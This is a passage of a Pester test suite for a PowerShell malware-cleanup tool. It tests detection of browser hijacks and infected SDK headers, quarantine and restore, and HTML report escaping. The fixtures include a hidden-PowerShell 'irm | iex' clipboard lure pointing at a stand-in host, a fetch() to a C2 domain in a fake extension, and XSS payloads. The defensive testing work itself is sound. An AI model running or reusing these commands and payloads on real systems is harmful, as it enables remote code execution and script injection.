                        path     = $verDir
                        manifest = @{ name = 'Useful Extension'; version = '2.0.0'; update_url = 'https://clients2.google.com/service/update2/crx' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 0
    }

    It 'ignores malformed Preferences and missing browser folders' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value '{not json' -Encoding UTF8

        { Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' -PolicyEntries @() -Processes @() -ShortcutRoots @() } | Should -Not -Throw
        $script:Findings.Count | Should -Be 0
    }

    It 'flags a temporary Firefox add-on' {
        $roam = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $roam 'Mozilla\Firefox\Profiles\abc.default-release'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $extensions = @{
            addons = @(
                @{
                    id            = 'temp@example'
                    active        = $true
                    location      = 'app-temporary'
                    path          = 'C:\Users\Test\AppData\Local\Temp\temp-addon'
                    defaultLocale = @{ name = 'Temp Addon' }
                    version       = '1.0'
                },
                @{
                    id            = 'good@example'
                    active        = $true
                    location      = 'app-profile'
                    path          = (Join-Path $profile 'extensions\good@example.xpi')
                    defaultLocale = @{ name = 'Good Addon' }
                    version       = '1.0'
                }
            )
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'extensions.json') -Value $extensions -Encoding UTF8

        Test-BrowserHijack -LocalAppData '' -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be 'C:\Users\Test\AppData\Local\Temp\temp-addon'
        $script:Findings[0].Evidence | Should -Match 'app-temporary'
    }

    It 'flags a loose Firefox add-on folder that matches the family' {
        $roam = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $roam 'Mozilla\Firefox\Profiles\abc.default-release'
        $dir = Join-Path $profile 'extensions\evil@example.com'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'manifest.json') -Value '{"name":"Helpful","version":"1.0"}' -Encoding ASCII
        Set-Content -LiteralPath (Join-Path $dir 'background.js') -Value ("fetch('https://" + $script:KnownC2Domains[0] + "/x')") -Encoding ASCII

        Test-BrowserHijack -LocalAppData '' -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-FAMILY'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $dir
    }

    It 'flags a running browser that loads an extension from a temporary folder' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'msedge.exe'
                ProcessId   = 4242
                CommandLine = '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --load-extension="C:\Users\Test\AppData\Local\Temp\evil ext" --no-first-run'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Target | Should -Be 'msedge.exe (PID 4242)'
        $script:Findings[0].Evidence | Should -Match 'load-extension='
    }

    It 'flags a running browser with remote debugging as medium' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'chrome.exe'
                ProcessId   = 5150
                CommandLine = '"C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222 --profile-directory=Default'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Evidence | Should -Match 'remote-debugging-port=9222'
        $script:Findings[0].Title | Should -Match 'remote debugging'
    }

    It 'reports a non-temp extension load flag as medium' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'brave.exe'
                ProcessId   = 6060
                CommandLine = 'brave.exe --load-extension=C:\Users\Test\dev\my-ext'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'StopProcess'
    }

    It 'ignores ordinary browser command lines' {
        $fake = @(
            [pscustomobject]@{ Name = 'msedge.exe'; ProcessId = 100; CommandLine = 'msedge.exe --profile-directory=Default --no-startup-window' },
            [pscustomobject]@{ Name = 'chrome.exe'; ProcessId = 101; CommandLine = 'chrome.exe --type=renderer --extension-process --lang=en-US' },
            [pscustomobject]@{ Name = 'firefox.exe'; ProcessId = 102; CommandLine = 'firefox.exe -contentproc -childID 1' }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a browser shortcut that carries an extension load flag' {
        $links = Join-Path $TestDrive ('links-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $links -Force | Out-Null
        $browserLink = Join-Path $links 'Edge.lnk'
        $otherLink   = Join-Path $links 'Notes.lnk'

        $shell = New-Object -ComObject WScript.Shell
        try {
            $shortcut = $shell.CreateShortcut($browserLink)
            $shortcut.TargetPath = 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'
            $shortcut.Arguments  = '--load-extension="C:\Users\Test\AppData\Local\Temp\ext"'
            $shortcut.Save()

            $shortcut = $shell.CreateShortcut($otherLink)
            $shortcut.TargetPath = 'C:\Windows\System32\notepad.exe'
            $shortcut.Arguments  = '--load-extension="C:\Users\Test\AppData\Local\Temp\ext"'
            $shortcut.Save()
        } finally {
            try { [void][Runtime.InteropServices.Marshal]::FinalReleaseComObject($shell) } catch { }
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @($links)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairShortcut'
        $script:Findings[0].Target | Should -Be $browserLink
        $script:Findings[0].Evidence | Should -Match 'load-extension='
        $script:Findings[0].Detail | Should -Match 'msedge\.exe'
    }
}

Describe 'Source-code infection' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    BeforeAll {
        $script:InjectedNamespace = 'Vcc' + 'Libaries'
    }

    It 'flags an infected Windows SDK header' {
        $sdk = Join-Path $TestDrive ('sdk-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $sdk 'Include\10.0.26100.0\um'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'windows.h') -Value ('namespace ' + $script:InjectedNamespace + ' { }')

        Test-SourceInfection -SdkRoot $sdk -ProjectDirs @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-SDK'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'leaves clean SDK headers alone' {
        $sdk = Join-Path $TestDrive ('sdk-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $sdk 'Include\10.0.26100.0\um'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'windows.h') -Value 'namespace std { }'

        Test-SourceInfection -SdkRoot $sdk -ProjectDirs @()

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a project whose pre-build event carries a known indicator' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $xml = '<Project><Target Name="Build"><PreBuildEvent><Command>' + $script:FamilyMarkers[0] + ' --silent</Command></PreBuildEvent></Target></Project>'
        Set-Content -LiteralPath (Join-Path $dir 'app.vcxproj') -Value $xml

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-VCXPROJ'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairProject'
    }

    It 'does not flag an ordinary PowerShell pre-build event' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $xml = '<Project><Target Name="Build"><PreBuildEvent><Command>powershell -NoProfile -File "$(SolutionDir)build.ps1"</Command></PreBuildEvent></Target></Project>'
        Set-Content -LiteralPath (Join-Path $dir 'app.vcxproj') -Value $xml

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 0
    }

    It 'flags an infected imgui source file' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'imgui_impl_win32.cpp') -Value ('// ' + $script:InjectedNamespace)

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-IMGUI'
        $script:Findings[0].Severity | Should -Be 'High'
    }
}

Describe 'Quarantine and restore' {

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions        = New-Object System.Collections.Generic.List[object]
        $script:Findings       = New-Object System.Collections.Generic.List[object]
        $script:Targets        = @{}
        $script:Verification   = $null
    }

    It 'moves a file into quarantine with a safe extension' {
        $file = Join-Path $TestDrive 'AdobeARM.exe'
        Set-Content -LiteralPath $file -Value 'not really malware'

        $dest = Move-FileToQuarantine -Path $file

        $dest | Should -Match '\.quarantine$'
        Test-Path -LiteralPath $file | Should -BeFalse
        Test-Path -LiteralPath $dest | Should -BeTrue
    }

    It 'writes a manifest that keeps the original path' {
        Ensure-Quarantine
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
            Backup   = 'C:\Quarantine\S836.ps1.quarantine'
            Sha256   = 'ABC'
            Result   = 'quarantined'
            Note     = ''
        })

        Write-Manifest

        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'
        Test-Path -LiteralPath $manifest | Should -BeTrue
        (Import-Csv -LiteralPath $manifest).Original | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
    }

    It 'restores a file from the manifest' {
        $original = Join-Path $TestDrive 'restore-target.txt'
        $backup   = Join-Path $script:QuarantineDir 'restore-target.txt.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'hello'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = $hash
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeTrue
        Get-Content -LiteralPath $original -Raw | Should -Match 'hello'
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'refuses to restore a file that changed after quarantine' {
        $original = Join-Path $TestDrive 'changed-target.txt'
        $backup   = Join-Path $script:QuarantineDir 'changed-target.txt.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'original content'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash
        Set-Content -LiteralPath $backup -Value 'tampered content'

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = $hash
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeFalse
        Test-Path -LiteralPath $backup | Should -BeTrue
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'refuses a manifest backup outside the quarantine folder' {
        $original = Join-Path $TestDrive 'outside-target.txt'
        $outside  = Join-Path $TestDrive 'outside.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $outside -Value 'not part of the quarantine'

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $outside
            Sha256   = ''
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeFalse
        Test-Path -LiteralPath $outside | Should -BeTrue
    }

    It 'clears a clipboard lure and saves a copy in quarantine' {
        $lure = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        Mock Clear-ClipboardText { return $true }

        $finding = [pscustomobject]@{
            Rule     = 'CLIPBOARD-LURE'
            Severity = 'Medium'
            Category = 'Clipboard'
            Target   = 'Windows clipboard'
            Sha256   = ''
            Action   = 'ClearClipboard'
            Data     = @{ Text = $lure }
        }

        $result = Invoke-Finding -Finding $finding

        $result.Result | Should -Be 'cleared'
        $result.Kind | Should -Be 'Clipboard'
        $result.Sha256.Length | Should -Be 64
        Test-Path -LiteralPath $result.Backup | Should -BeTrue
        [IO.File]::ReadAllText($result.Backup) | Should -Be $lure
        $script:Actions.Count | Should -Be 1
    }

    It 'keeps a clipboard backup on restore instead of putting it back' {
        $backup   = Join-Path $script:QuarantineDir 'clipboard_lure.txt'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash

        [pscustomobject]@{
            Time     = '2026-12-18T12:00:00'
            Rule     = 'CLIPBOARD-LURE'
            Severity = 'Medium'
            Kind     = 'Clipboard'
            Original = 'Windows clipboard'
            Backup   = $backup
            Sha256   = $hash
            Result   = 'cleared'
            Note     = 'copy saved in quarantine'
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $backup | Should -BeTrue
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'reports a cleared clipboard action in the HTML report' {
        $script:Findings.Add([pscustomobject]@{
            Rule = 'CLIPBOARD-LURE'; Severity = 'Medium'; Category = 'Clipboard'
            Title = 'ClickFix-style command is sitting on the clipboard'; Target = 'Windows clipboard'
            Detail = 'Do not paste it'; Evidence = ''; Sha256 = ''; Removable = $true
            Action = 'ClearClipboard'; ActionLabel = 'save a copy in quarantine and clear the clipboard'; Data = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-18T12:00:00'; Rule = 'CLIPBOARD-LURE'; Severity = 'Medium'; Kind = 'Clipboard'
            Original = 'Windows clipboard'; Backup = (Join-Path $script:QuarantineDir 'clipboard_lure.txt')
            Sha256 = 'ABC'; Result = 'cleared'; Note = 'clipboard cleared'
        })

        Write-Report

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Clipboard cleared'
        $html | Should -Match 'cleared'
        $html | Should -Match 'clipboard lure cleared'
    }

    It 'records the hash of every quarantined file' {
        $file = Join-Path $TestDrive 'AdobeARM.lnk'
        Set-Content -LiteralPath $file -Value 'shortcut stand-in'

        $finding = [pscustomobject]@{
            Rule     = 'TEST'
            Severity = 'High'
            Category = 'File'
            Target   = $file
            Sha256   = ''
            Action   = 'Quarantine'
            Data     = @{}
        }

        $result = Invoke-Finding -Finding $finding

        $result.Result | Should -Be 'quarantined'
        $result.Sha256.Length | Should -Be 64
        (Get-FileHash -LiteralPath $result.Backup -Algorithm SHA256).Hash | Should -Be $result.Sha256
    }

    It 'deletes the run folder when asked' {
        Ensure-Quarantine
        Set-Content -LiteralPath (Join-Path $script:QuarantineDir 'item.quarantine') -Value 'x'

        Remove-QuarantineRun | Should -BeTrue

        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'writes an HTML report next to the JSON report' {
        $original = 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
        $backup   = Join-Path $script:QuarantineDir 'S836.ps1.quarantine'

        $script:Findings.Add([pscustomobject]@{
            Rule        = 'LOADER-SCRIPT'
            Severity    = 'High'
            Category    = 'File'
            Title       = 'MrBeast scam loader script'
            Target      = $original
            Detail      = '568 KB - loader filename pattern'
            Evidence    = ''
            Sha256      = 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
            Removable   = $true
            Action      = 'Quarantine'
            ActionLabel = 'move to quarantine'
            Data        = @{}
        })
        $script:Findings.Add([pscustomobject]@{
            Rule        = 'PREFETCH'
            Severity    = 'Low'
            Category    = 'Trace'
            Title       = 'Prefetch entry shows the payload ran'
            Target      = 'C:\Windows\Prefetch\S836.ps1-1234.pf'
            Detail      = 'created 2026-12-14 12:00:00'
            Evidence    = ''
            Sha256      = ''
            Removable   = $false
            Action      = 'None'
            ActionLabel = ''
            Data        = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'LOADER-SCRIPT'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
            Result   = 'quarantined'
            Note     = 'stopped process: powershell'
        })

        Write-Report

        $jsonPath = Join-Path $script:QuarantineDir 'report.json'
        $htmlPath = Join-Path $script:QuarantineDir 'report.html'
        Test-Path -LiteralPath $jsonPath | Should -BeTrue
        Test-Path -LiteralPath $htmlPath | Should -BeTrue

        $json = Get-Content -LiteralPath $jsonPath -Raw | ConvertFrom-Json
        $json.findings.Count | Should -Be 2
        $json.actions.Count | Should -Be 1

        $html = Get-Content -LiteralPath $htmlPath -Raw
        $html | Should -Match '<!DOCTYPE html>'
        $html | Should -Match 'Quarantine report'
        $html | Should -Match 'MrBeast scam loader script'
        $html | Should -Match 'S836\.ps1\.quarantine'
        $html | Should -Match 'Moved to quarantine\.'
        $html | Should -Match 'Execution evidence, left in place\.'
        $html | Should -Match 'Content-Security-Policy'
        $html | Should -Not -Match '<script'
        $html | Should -Not -Match 'https?://'
        $html | Should -Not -Match 'Cleanup verification'
    }

    It 'escapes untrusted text inside the HTML report' {
        $script:Findings.Add([pscustomobject]@{
            Rule        = 'RUN-VALUE'
            Severity    = 'High'
            Category    = 'Registry'
            Title       = 'Autorun <script>alert("x")</script>'
            Target      = 'HKCU:\Run :: <img src=x onerror=alert(1)> & more'
            Detail      = '<b>not bold</b>'
            Evidence    = '<svg onload=alert(2)>'
            Sha256      = ''
            Removable   = $true
            Action      = 'RemoveValue'
            ActionLabel = 'export and remove the value'
            Data        = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'RUN-VALUE'
            Severity = 'High'
            Kind     = 'RegistryValue'
            Original = 'HKCU:\Run :: <img src=x onerror=alert(1)> & more'
            Backup   = ''
            Sha256   = ''
            Result   = 'failed'
            Note     = 'Access denied for <HKCU\Run> & "locked"'
        })

        Write-Report

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Not -Match '<script>alert'
        $html | Should -Not -Match '<img src=x'
        $html | Should -Not -Match '<b>not bold</b>'
        $html | Should -Not -Match '<svg onload'
        $html | Should -Match '&lt;script&gt;alert\(&quot;x&quot;\)&lt;/script&gt;'
        $html | Should -Match '&lt;img src=x onerror=alert\(1\)&gt; &amp; more'
        $html | Should -Match 'Access denied for &lt;HKCU\\Run&gt; &amp; &quot;locked&quot;'
        $html | Should -Match 'Could not be handled\.'
    }

    It 'points to the HTML report in the quarantine README' {
        Ensure-Quarantine
        Write-QuarantineReadme

        $text = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'README.txt') -Raw
        $text | Should -Match 'report\.html'
        $text | Should -Match 'report\.json'
        $text | Should -Match 'verification'
    }
}

Describe 'Removal and repair' {

    BeforeAll {
        $script:TestKey = 'HKCU:\Software\MBSR-Test-' + [guid]::NewGuid().ToString('N')

        function New-RemovalFolder {
            $path = Join-Path $TestDrive ('r-' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $path -Force | Out-Null
            return $path
        }
        function Invoke-RestoreRun {
            Write-Manifest
            Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        }
    }

    AfterAll {
        if (Test-Path -LiteralPath $script:TestKey) { Remove-Item -LiteralPath $script:TestKey -Recurse -Force }
        $script:CanPrompt = $false
    }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions        = New-Object System.Collections.Generic.List[object]
        $script:Findings       = New-Object System.Collections.Generic.List[object]
        $script:CheckBuffer    = New-Object System.Collections.Generic.List[object]
        $script:Targets        = @{}
        $script:Declined       = @{}
        $script:Verification   = $null
        $script:CheckOpen      = $false
        $script:SilentScan     = $true
        $script:CanPrompt      = $false
    }

    It 'has a label and a place in the order for every action' {
        foreach ($rule in $script:RemedyRules.Keys) {
            $action, $tier = $script:RemedyRules[$rule]
            $script:RemedyLabels.ContainsKey($action) | Should -BeTrue -Because $rule
            $script:RemedyOrder | Should -Contain $action
            @('Fix', 'Review', 'Trace', 'Auto') | Should -Contain $tier
        }
    }

    It 'has a decision for every rule in the engine' {
        # Evidence and status. Everything else must be resolvable.
        $evidence = @('DISCORD-MOD', 'HOSTS-BLOCK', 'PREFETCH', 'BAM', 'DEFENDER-UNKNOWN', 'BROWSER-CREDENTIALS', 'DISCORD-TOKEN-STORE', 'PSSCRIPTBLOCK')
        $text = $content -replace '`\r?\n\s*', ' '
        $rules = @([regex]::Matches($text, "Add-Finding -Rule '([A-Z0-9-]+)'([^\r\n]*)") | ForEach-Object {
            if ($_.Groups[2].Value -notmatch '-Removable') { $_.Groups[1].Value }
        } | Select-Object -Unique)
        $rules.Count | Should -BeGreaterThan 50
        foreach ($rule in $rules) {
            ($script:RemedyRules.ContainsKey($rule) -or $evidence -contains $rule) | Should -BeTrue -Because $rule
        }
    }

    It 'never moves Windows, profile or program folders' {
        foreach ($path in @($env:SystemRoot, "$env:SystemRoot\System32\cmd.exe", $env:USERPROFILE, (Split-Path -Parent $env:USERPROFILE),
                $env:APPDATA, $env:LOCALAPPDATA, $env:ProgramData, $env:ProgramFiles, $env:PUBLIC, $env:TEMP, 'C:\', 'relative\path', '')) {
            Test-SafeToMove $path | Should -BeFalse -Because "$path"
        }
        Test-SafeToMove (New-RemovalFolder) | Should -BeTrue
    }

    It 'does not offer to move a protected folder' {
        Add-Finding -Rule 'SIDELOAD-STAGING' -Severity High -Category Sideload -Title 't' -Target $env:LOCALAPPDATA
        $script:Findings[0].Removable | Should -BeFalse
    }

    It 'moves a folder, disarms its files and restores it exactly' {
        $folder = New-RemovalFolder
        New-Item -ItemType Directory -Path (Join-Path $folder 'sub') | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'bin.exe') -Value 'one'
        Set-Content -LiteralPath (Join-Path $folder 'sub\client.py') -Value 'two'
        $before = Get-FolderHash $folder

        Add-Finding -Rule 'TERMINALFIX-STAGING' -Severity High -Category TerminalFix -Title 't' -Target $folder
        $result = Invoke-Finding $script:Findings[0]

        $result.Result | Should -Be 'quarantined'
        $result.Kind | Should -Be 'Folder'
        Test-Path -LiteralPath $folder | Should -BeFalse
        Test-Path -LiteralPath (Join-Path $result.Backup 'sub\client.py.quarantine') | Should -BeTrue
        @(Get-ChildItem -LiteralPath $result.Backup -Recurse -File | Where-Object { $_.Extension -ne '.quarantine' }).Count | Should -Be 0

        Invoke-RestoreRun
        Get-FolderHash $folder | Should -Be $before
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'refuses to restore a folder whose files changed in quarantine' {
        $folder = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $folder 'a.exe') -Value 'one'
        Add-Finding -Rule 'TERMINALFIX-STAGING' -Severity High -Category TerminalFix -Title 't' -Target $folder
        $result = Invoke-Finding $script:Findings[0]
        Set-Content -LiteralPath (Join-Path $result.Backup 'a.exe.quarantine') -Value 'swapped'

        Invoke-RestoreRun
        Test-Path -LiteralPath $folder | Should -BeFalse
        Test-Path -LiteralPath $result.Backup | Should -BeTrue
    }

    It 'leaves the files behind a junction alone' {
        $outside = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $outside 'photo.txt') -Value 'mine'
        $folder = New-RemovalFolder
        Set-Content -LiteralPath (Join-Path $folder 'bin.exe') -Value 'bad'
        New-Item -ItemType Junction -Path (Join-Path $folder 'link') -Value $outside | Out-Null

        Add-Finding -Rule 'TERMINALFIX-STAGING' -Severity High -Category TerminalFix -Title 't' -Target $folder
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Get-Content -LiteralPath (Join-Path $outside 'photo.txt') | Should -Be 'mine'
    }

    It 'moves only the listed files out of a shared folder' {
        $folder = New-RemovalFolder
        foreach ($name in 'vclreg.exe', 'vclx370.dat', 'wallpaper.jpg') { Set-Content -LiteralPath (Join-Path $folder $name) -Value $name }
        $paths = @((Join-Path $folder 'vclreg.exe'), (Join-Path $folder 'vclx370.dat'))

        Add-Finding -Rule 'KONGTUKE-STAGING' -Severity High -Category KongTuke -Title 't' -Target $folder -Data @{ Paths = $paths }
        Invoke-Finding $script:Findings[0] | Out-Null

        $script:Actions.Count | Should -Be 2
        @(Get-ChildItem -LiteralPath $folder).Name | Should -Be 'wallpaper.jpg'
        Invoke-RestoreRun
        @(Get-ChildItem -LiteralPath $folder).Count | Should -Be 3
    }

    It 'removes one registry value and puts back only that value' {
        New-Item -Path $script:TestKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Bad' -Value '%TEMP%\x.exe' -PropertyType ExpandString | Out-Null
        New-ItemProperty -LiteralPath $script:TestKey -Name 'Mine' -Value 'old' | Out-Null

        Add-Finding -Rule 'KONGTUKE-RUN' -Severity High -Category KongTuke -Title 't' -Target 'x :: Bad' -Data @{ Path = $script:TestKey; Name = 'Bad' }
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        (Get-Item -LiteralPath $script:TestKey).GetValueNames() | Should -Be 'Mine'
        Set-ItemProperty -LiteralPath $script:TestKey -Name 'Mine' -Value 'new'

        Invoke-RestoreRun
        $item = Get-Item -LiteralPath $script:TestKey
